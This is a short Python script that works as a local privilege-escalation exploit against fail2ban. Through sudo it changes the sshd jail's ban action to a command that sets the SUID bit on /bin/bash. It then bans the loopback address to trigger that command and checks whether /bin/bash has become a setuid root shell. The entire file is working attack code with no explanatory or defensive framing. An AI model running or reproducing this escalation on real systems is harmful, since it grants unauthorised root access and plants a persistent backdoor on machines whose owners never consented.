#!/usr/bin/env python3
import subprocess
import sys
import os
import stat

BASH_PATH = "/bin/bash"

def run_command(command):
    try:
        result = subprocess.run(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        if result.returncode != 0:
            print(f"Error running command: {command}\nError text: {result.stderr.decode()}")
            return False
        else:
            print("Command exit text: " + result.stdout.decode())
            return True
    except Exception as exc:
        print(f"Error occured while running command:\n{command}\n exception code:\n{exc}")
        return False

def main():
    command = f"sudo /usr/bin/fail2ban-client set sshd action iptables-multiport actionban \"{BASH_PATH} -c 'chmod u+s {BASH_PATH}'\""
    if not run_command(command):
        sys.exit(1)
    
    if not run_command("sudo /usr/bin/fail2ban-client set sshd banip 127.0.0.1"):
        sys.exit(1)


    try:
        file_stat = os.stat(BASH_PATH)
        if file_stat.st_mode & stat.S_ISUID:
            print(f"SUID bit successfully installed to {BASH_PATH}")
        else:
            print(f"SUID bit not installed on {BASH_PATH}")
    except Exception as e:
        print(f"Exception: {e}")

if __name__ == "__main__":
    main()